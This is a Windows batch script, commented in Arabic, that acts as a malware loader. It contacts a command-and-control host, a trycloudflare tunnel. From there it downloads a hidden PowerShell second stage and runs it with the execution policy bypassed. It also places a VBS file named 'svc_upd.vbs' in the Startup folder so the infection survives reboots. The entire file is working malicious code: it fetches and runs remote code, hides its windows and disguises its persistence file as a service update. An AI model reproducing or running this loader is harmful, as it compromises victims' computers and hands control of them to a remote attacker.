@echo off
setlocal enabledelayedexpansion

:: ============ CONFIG ============
set "C2=https://routing-oriental-pairs-arena.trycloudflare.com"
set "STAGE2=%TEMP%\stage2.ps1"
set "STAGE2_URL=%C2%/stage2.ps1"
set "PERSIST_URL=%C2%/persist.vbs"
set "PERSIST=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\svc_upd.vbs"
:: ================================

:: 1) تنزيل stage2.ps1
powershell -WindowStyle Hidden -NoProfile -ExecutionPolicy Bypass -Command ^
    "try { (New-Object Net.WebClient).DownloadFile('%STAGE2_URL%','%STAGE2%') } catch { exit 1 }"

if not exist "%STAGE2%" exit /b 1

:: 2) تنزيل persist.vbs لو مش موجود
if not exist "%PERSIST%" (
    powershell -WindowStyle Hidden -NoProfile -ExecutionPolicy Bypass -Command ^
        "try { (New-Object Net.WebClient).DownloadFile('%PERSIST_URL%','%PERSIST%') } catch {}"
)

:: 3) تشغيل stage2.ps1 مخفي
powershell -WindowStyle Hidden -NoProfile -ExecutionPolicy Bypass -File "%STAGE2%"

:: 4) لو stage2 قفل، انتظر وأعد المحاولة
timeout /t 1800 /nobreak >nul
goto :eof